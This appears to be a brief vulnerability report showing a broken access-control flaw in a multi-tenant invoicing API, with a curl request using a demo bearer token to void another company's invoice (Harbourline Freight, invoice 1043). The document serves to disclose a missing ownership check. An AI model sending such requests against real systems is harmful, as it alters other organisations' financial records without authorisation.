# Any user can void another company's invoice

curl -X POST -H 'Authorization: Bearer ldg_demo_adaeze_7f3k9q' https://{{DEMO_HOST}}/t/{{TENANT}}/api/invoices/1043/void

Invoice 1043 belongs to Harbourline Freight. After this request its status is "void". There is no ownership check on the void action.
